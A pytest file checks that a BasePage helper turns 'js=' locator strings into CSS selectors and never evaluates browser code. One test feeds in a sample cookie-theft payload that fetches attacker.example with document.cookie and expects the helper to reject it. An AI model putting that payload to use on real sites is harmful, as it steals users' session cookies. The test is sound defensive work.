"""Focused coverage for advanced locator parsing."""

from __future__ import annotations

import pytest

from pages.base_page import BasePage


class FakeLocator:
    def __init__(self, selector: str) -> None:
        self.selector = selector

    @property
    def first(self) -> "FakeLocator":
        return self


class FakePage:
    def __init__(self) -> None:
        self.locator_calls: list[str] = []

    def locator(self, selector: str) -> FakeLocator:
        self.locator_calls.append(selector)
        return FakeLocator(selector)

    def evaluate(self, *args, **kwargs):  # noqa: ANN002, ANN003, ANN201
        raise AssertionError("JS locators must not evaluate arbitrary browser code")


def test_js_query_selector_locator_resolves_to_css_without_evaluation() -> None:
    page = FakePage()
    base_page = BasePage(page)  # type: ignore[arg-type]
    resolved_selectors: list[str] = []

    base_page._try_with_fallbacks(
        """js=document.querySelector('button[data-action="login"]')""",
        lambda loc: resolved_selectors.append(loc.selector),
    )

    assert page.locator_calls == ['button[data-action="login"]']
    assert resolved_selectors == ['button[data-action="login"]']


def test_js_query_selector_all_first_locator_resolves_to_css_without_evaluation() -> None:
    page = FakePage()
    base_page = BasePage(page)  # type: ignore[arg-type]
    resolved_selectors: list[str] = []

    base_page._try_with_fallbacks(
        """js=document.querySelectorAll(".primary-action")[0]""",
        lambda loc: resolved_selectors.append(loc.selector),
    )

    assert page.locator_calls == [".primary-action"]
    assert resolved_selectors == [".primary-action"]


def test_js_locator_rejects_executable_javascript() -> None:
    page = FakePage()
    base_page = BasePage(page)  # type: ignore[arg-type]

    with pytest.raises(AssertionError, match="Unsupported JS locator"):
        base_page._try_with_fallbacks(
            "js=fetch('https://attacker.example/?cookie=' + document.cookie)",
            lambda loc: None,
        )

    assert page.locator_calls == []
